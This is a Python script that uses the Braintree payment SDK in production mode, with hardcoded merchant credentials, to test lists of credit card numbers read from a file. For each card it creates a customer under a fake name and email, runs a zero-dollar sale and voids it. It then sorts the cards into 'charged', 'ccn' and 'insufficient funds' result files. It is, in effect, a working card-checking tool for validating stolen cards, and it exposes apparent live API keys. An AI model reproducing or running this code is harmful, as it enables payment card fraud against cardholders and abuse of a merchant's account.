import braintree
import faker
import os
import threading
from tkinter import Tk
from colorama import Fore, init
import random

init(autoreset=True)
print_lock = threading.Lock()


merchant_id = "347w3sw27fxpjmyv"
public_key = "8bt266dv8bqywy87"
private_key = "4a7710c7480578f85e360064a6a6c283"

threads = 1

results_dir = os.path.join(os.path.dirname(os.path.realpath(__file__)), 'results')
os.makedirs(results_dir, exist_ok=True)

def generate_email():
    domains = ["gmail.com", "hotmail.com"]
    fake = faker.Faker('en_US')
    return fake.user_name() + "@" + random.choice(domains)

def tokenize_and_validate_card(card_info):

    card_str = '|'.join(card_info)

    try:
        gateway = braintree.BraintreeGateway(
            braintree.Configuration(
                environment=braintree.Environment.Production,
                merchant_id=merchant_id,
                public_key=public_key,
                private_key=private_key
            )
        )
        fake = faker.Faker('en_US')
        first_name = fake.first_name()
        last_name = fake.last_name()
        email = generate_email()

        result = gateway.customer.create({
            "first_name": first_name,
            "last_name": last_name,
            "email": email,
        })

        if not result.is_success:
            raise Exception("Failed to create customer: " + result.message)


        result = gateway.transaction.sale({
            "amount": "0.00",
            "credit_card": {
                "number": card_info[0],
                "expiration_month": card_info[1],
                "expiration_year": card_info[2],
                "cvv": card_info[3],
            },
            "options": {
                "submit_for_settlement": False,
            }
        })
        if result.is_success:
            void_result = gateway.transaction.void(result.transaction.id)
            if void_result.is_success:
                with print_lock:
                    print(Fore.CYAN + "[+] " + Fore.WHITE + f"{card_str} = " + Fore.GREEN + "Charged successfully")
                    with open(os.path.join(results_dir, 'charged.txt'), 'a') as f:
                        f.write(card_str + '\n')
            else:
                with print_lock:
                    print(Fore.CYAN + "[+] " + Fore.WHITE + f"{card_str} = " + Fore.RED + f"Charge successful, but failed to void transaction: {void_result.message}")
                    with open(os.path.join(results_dir, 'charged.txt'), 'a') as f:
                        f.write(card_str + '\n')
        else:
            with print_lock:
                print(Fore.CYAN + "[+] " + Fore.WHITE + f"{card_str} = " + Fore.RED + f"{result.message}")
                if 'Card Issuer Declined CVV' in result.message:
                    with open(os.path.join(results_dir, 'ccn.txt'), 'a') as f:
                        f.write(card_str + '\n')
                elif 'Insufficient Funds' in result.message:
                    with open(os.path.join(results_dir, 'insufficient_funds.txt'), 'a') as f:
                        f.write(card_str + '\n')
    except Exception as e:
        with print_lock:
            print(Fore.CYAN + "[+] " + Fore.WHITE + f"{card_str} = " + Fore.RED + f"Error occurred: {e}")

Tk().withdraw()  
filename = "vip.txt" 

with open(filename, 'r') as file:
    lines = file.readlines()

print("\033[48;5;240m")

for i in range(0, len(lines), threads):
    thread_list = []
    for line in lines[i:i+threads]:
        card_info = line.strip().split('|')
        thread = threading.Thread(target=tokenize_and_validate_card, args=(card_info,))
        thread_list.append(thread)
        thread.start()

    for thread in thread_list:
        thread.join()

print("\033[0m")

